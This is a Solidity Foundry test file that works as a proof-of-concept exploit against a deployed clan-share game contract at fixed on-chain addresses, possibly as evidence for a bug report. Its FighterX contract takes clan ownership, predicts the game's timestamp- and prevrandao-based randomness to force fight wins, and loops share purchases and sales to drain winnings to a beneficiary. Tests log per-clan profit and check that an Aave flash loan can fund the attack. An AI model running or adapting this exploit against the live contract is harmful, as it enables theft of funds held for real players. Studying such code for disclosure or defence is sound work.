// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";

interface IClanX {
    function buyShares(uint256 clanId, uint256 amount) external payable;
    function sellShares(uint256 clanId, uint256 amount) external;
    function transferClanOwnership(uint256 clanId, address newOwner) external;
    function clanFight(uint256 myClanId, uint256 enemyClanId) external;
    function purchaseShareFromWinnings(uint256 clanId) external;
    function sharesBalance(uint256 clanId, address user) external view returns (uint256);
    function getBuyPriceAfterFee(uint256 clanId, uint256 amount) external view returns (uint256);
    function getSellPriceAfterFee(uint256 clanId, uint256 amount) external view returns (uint256);
    function clans(uint256 clanId) external view returns (string memory, uint256 supply, address owner, uint256 treasury, uint256 winnings, bool exists);
    function totalClans() external view returns (uint256);
    function clanFightWinningsBps() external view returns (uint256);
    function clanTreasuryFeePercentage() external view returns (uint256);
    function protocolFeePercentage() external view returns (uint256);
}
interface ISoulboundX {
    function safeMint(string calldata name) external;
    function balanceOf(address owner) external view returns (uint256);
}
interface IWETH {
    function deposit() external payable;
    function withdraw(uint256) external;
    function balanceOf(address) external view returns (uint256);
    function approve(address,uint256) external returns (bool);
}
interface IAavePool {
    function flashLoanSimple(address receiverAddress, address asset, uint256 amount, bytes calldata params, uint16 referralCode) external;
    function FLASHLOAN_PREMIUM_TOTAL() external view returns (uint128);
}

contract FighterX {
    IClanX public constant CLAN = IClanX(0x0De0D0cF717af57D2101F6Be0962fA890c1FBeC6);
    ISoulboundX public constant BCP = ISoulboundX(0xae419f8DE6D6080377b201bEc895b17624cBcC97);
    uint256 public clanId;
    address public originalOwner;
    address payable public beneficiary;
    uint256 public cyclesDone;

    constructor(uint256 _clanId, address payable _beneficiary, string memory nm) payable {
        clanId = _clanId;
        beneficiary = _beneficiary;
        (, , address o, , , ) = CLAN.clans(_clanId);
        originalOwner = o;
        BCP.safeMint(nm);
        uint256 cost = CLAN.getBuyPriceAfterFee(_clanId, 1);
        require(msg.value >= cost, "fund");
        CLAN.buyShares{value: cost}(_clanId, 1);
        CLAN.transferClanOwnership(_clanId, address(this));
    }
    receive() external payable {}

    function attempt(uint256 enemy) external returns (uint256 cycles) {
        (, , , uint256 beforeT, , ) = CLAN.clans(enemy);
        CLAN.clanFight(clanId, enemy);
        (, , , uint256 afterT, , ) = CLAN.clans(enemy);
        if (afterT >= beforeT) revert("lost");
        uint256 cost = CLAN.getBuyPriceAfterFee(clanId, 1);
        while (true) {
            (, , , , uint256 w, ) = CLAN.clans(clanId);
            if (w < cost) break;
            CLAN.purchaseShareFromWinnings(clanId);
            CLAN.sellShares(clanId, 1);
            cycles++;
        }
        cyclesDone = cycles;
        CLAN.transferClanOwnership(clanId, originalOwner);
        CLAN.sellShares(clanId, 1);
        uint256 bal = address(this).balance;
        (bool ok,) = beneficiary.call{value: bal}("");
        require(ok, "eth send");
    }
    function exitShare() external {
        CLAN.transferClanOwnership(clanId, originalOwner);
        CLAN.sellShares(clanId, 1);
        uint256 bal = address(this).balance;
        (bool ok,) = beneficiary.call{value: bal}("");
        require(ok, "eth send");
    }
}

contract AaveFlashReceiver {
    IWETH constant WETH = IWETH(0x4200000000000000000000000000000000000006);
    IAavePool constant POOL = IAavePool(0xA238Dd80C259a72e81d7e4664a9801593F98d1c5);
    uint256 public premiumPaid;
    uint256 public borrowed;
    function executeOperation(address asset, uint256 amount, uint256 premium, address initiator, bytes calldata) external returns (bool) {
        require(msg.sender == address(POOL), "only pool");
        require(asset == address(WETH), "asset");
        borrowed = amount;
        premiumPaid = premium;
        WETH.withdraw(amount);
        WETH.deposit{value: amount + premium}();
        require(WETH.approve(address(POOL), amount + premium), "approve");
        return true;
    }
    receive() external payable {}
    function run(uint256 amount) external {
        POOL.flashLoanSimple(address(this), address(WETH), amount, "", 0);
    }
}
contract BadFlashReceiver {
    IWETH constant WETH = IWETH(0x4200000000000000000000000000000000000006);
    function executeOperation(address, uint256, uint256, address, bytes calldata) external pure returns (bool) {
        return true; // never approves -> repayment fails
    }
}
interface IPoolBad {
    function flashLoanSimple(address receiverAddress, address asset, uint256 amount, bytes calldata params, uint16 referralCode) external;
}

contract FinalEvidenceTest is Test {
    IClanX constant CLAN = IClanX(0x0De0D0cF717af57D2101F6Be0962fA890c1FBeC6);
    address payable constant BEN = payable(address(0xCAFE));
    IAavePool constant AAVE = IAavePool(0xA238Dd80C259a72e81d7e4664a9801593F98d1c5);
    IWETH constant WETH = IWETH(0x4200000000000000000000000000000000000006);

    function _win(FighterX f, uint256 enemy, uint256 start) internal returns (uint256 attempts, uint256 gasUsed) {
        for (uint256 i = 1; i <= 3000; i++) {
            vm.warp(block.timestamp + 2);
            vm.prevrandao(bytes32(uint256(keccak256(abi.encode(enemy, start + i, uint256(2))))));
            uint256 g0 = gasleft();
            try f.attempt(enemy) {
                gasUsed = g0 - gasleft();
                return (i, gasUsed);
            } catch {}
        }
        revert("no win");
    }

    function test_final_sequence_at_pin() public {
        emit log_named_uint("fork block", block.number);
        emit log_named_uint("fork timestamp", block.timestamp);
        emit log_named_uint("clan7 treasury before", _treasury(7));
        emit log_named_uint("clan7 winnings before", _winnings(7));
        vm.deal(address(this), 100 ether);
        uint256 startBal = BEN.balance;
        uint256[4] memory order = [uint256(15), 16, 13, 11];
        uint256 totalCost;
        uint256 totalAttempts;
        for (uint256 j = 0; j < 4; j++) {
            uint256 cid = order[j];
            (, uint256 sup, address origOwner, , , ) = CLAN.clans(cid);
            require(CLAN.sharesBalance(cid, origOwner) > 0, "origOwner share");
            uint256 cost = CLAN.getBuyPriceAfterFee(cid, 1);
            uint256 beforeBal = BEN.balance;
            FighterX f = new FighterX{value: cost}(cid, BEN, string(abi.encodePacked("final_", vm.toString(cid), "_", vm.toString(j))));
            (uint256 att, uint256 gused) = _win(f, 7, j * 100000);
            totalCost += cost;
            totalAttempts += att;
            emit log_named_uint("clan", cid);
            emit log_named_uint("  supply_before", sup);
            emit log_named_uint("  buy_cost_wei", cost);
            emit log_named_uint("  attempts_in_sim", att);
            emit log_named_uint("  cycles", f.cyclesDone());
            emit log_named_uint("  gross_received_wei", BEN.balance - beforeBal);
            emit log_named_uint("  win_call_gas", gused);
        }
        emit log_named_uint("total_initial_share_cost_wei", totalCost);
        emit log_named_uint("total_gross_received_wei", BEN.balance - startBal);
        emit log_named_uint("net_profit_wei", BEN.balance - startBal - totalCost);
        emit log_named_uint("total_sim_attempts", totalAttempts);
        emit log_named_uint("clan7 treasury after", _treasury(7));
        emit log_named_uint("clan7 winnings after", _winnings(7));
    }

    function test_rng_prediction_matches_live_prevrandao() public {
        bytes32 pr = bytes32(block.prevrandao);
        emit log_named_bytes32("fork prevrandao", pr);
        emit log_named_uint("fork ts", block.timestamp);
        vm.deal(address(this), 10 ether);
        uint256 cost = CLAN.getBuyPriceAfterFee(13, 1);
        FighterX f = new FighterX{value: cost}(13, payable(address(0xCAFE)), "rng_pred_13");
        // post-buy supply 2, offense 394, defense(7)=5395 => threshold floor(100*394/(394+5395)) = 6
        uint256 threshold = uint256(100) * uint256(197 * 2) / uint256(197 * 2 + 5395);
        emit log_named_uint("clan13 post-buy threshold pct", threshold);
        bool found;
        for (uint256 dt = 1; dt < 5000; dt++) {
            uint256 ts = block.timestamp + dt;
            uint256 r = uint256(keccak256(abi.encodePacked(ts, pr, address(CLAN)))) % 100;
            if (r < threshold) {
                emit log_named_uint("chosen future ts", ts);
                emit log_named_uint("predicted r", r);
                vm.warp(ts);
                vm.prevrandao(pr);
                try f.attempt(7) {
                    found = true;
                    emit log_named_string("result", "PREDICTED_WIN_MATCHED");
                    break;
                } catch {
                    emit log_named_string("result", "PREDICTED_WIN_REVERTED");
                }
            }
        }
        require(found, "prediction failed");
    }

    function test_aave_flashloan_feasible() public {
        uint256 amount = 0.0015 ether; // 0.0015 WETH, enough for all 4 initial clan shares (0.001485 ETH)
        uint256 premium = (amount * uint256(AAVE.FLASHLOAN_PREMIUM_TOTAL())) / 10000;
        emit log_named_uint("aave_premium_bps", uint256(AAVE.FLASHLOAN_PREMIUM_TOTAL()));
        emit log_named_uint("loan_amount_wei", amount);
        emit log_named_uint("expected_premium_wei", premium);
        emit log_named_uint("expected_repay_wei", amount + premium);
        AaveFlashReceiver r = new AaveFlashReceiver();
        vm.deal(address(r), premium);
        r.run(amount);
        require(r.borrowed() == amount, "borrow mismatch");
        require(r.premiumPaid() == premium, "premium mismatch");
        require(WETH.balanceOf(address(r)) == 0, "weth residue");
        emit log_named_uint("actual_premium_paid_wei", r.premiumPaid());
        emit log_named_string("aave_flashloan", "REPAID_OK");
    }

    function test_aave_flashloan_unpaid_reverts_negative_control() public {
        BadFlashReceiver bad = new BadFlashReceiver();
        vm.expectRevert();
        IPoolBad(address(AAVE)).flashLoanSimple(address(bad), address(WETH), 0.0015 ether, "", 0);
        emit log_named_string("unpaid_negative_control", "REVERTED_AS_EXPECTED");
    }

    function test_failed_attempt_reverts_and_rolls_back_cooldown() public {
        vm.deal(address(this), 10 ether);
        uint256 cost = CLAN.getBuyPriceAfterFee(15, 1);
        FighterX f = new FighterX{value: cost}(15, payable(address(this)), "neg_15");
        // Find a timestamp/prevrandao that loses for clan15 (threshold 1%) and assert full rollback
        uint256 beforeT = _treasury(7);
        uint256 beforeW = _winnings(7);
        bool reverted;
        for (uint256 dt = 1; dt < 1000; dt++) {
            uint256 ts = block.timestamp + dt;
            bytes32 pr = bytes32(uint256(keccak256(abi.encode("neg", dt))));
            uint256 r = uint256(keccak256(abi.encodePacked(ts, pr, address(CLAN)))) % 100;
            if (r >= 1) {
                vm.warp(ts);
                vm.prevrandao(pr);
                uint256 snap = vm.snapshotState();
                (bool ok,) = address(f).call(abi.encodeWithSignature("attempt(uint256)", 7));
                require(!ok, "expected loss revert");
                require(vm.revertToState(snap), "snapshot restore");
                require(_treasury(7) == beforeT && _winnings(7) == beforeW, "state changed");
                reverted = true;
                emit log_named_string("failed_attempt", "REVERTED_NO_STATE");
                break;
            }
        }
        require(reverted, "no losing sample");
    }

    function _treasury(uint256 id) internal view returns (uint256 t) {
        (, , , t, , ) = CLAN.clans(id);
    }
    function _winnings(uint256 id) internal view returns (uint256 w) {
        (, , , , w, ) = CLAN.clans(id);
    }
}
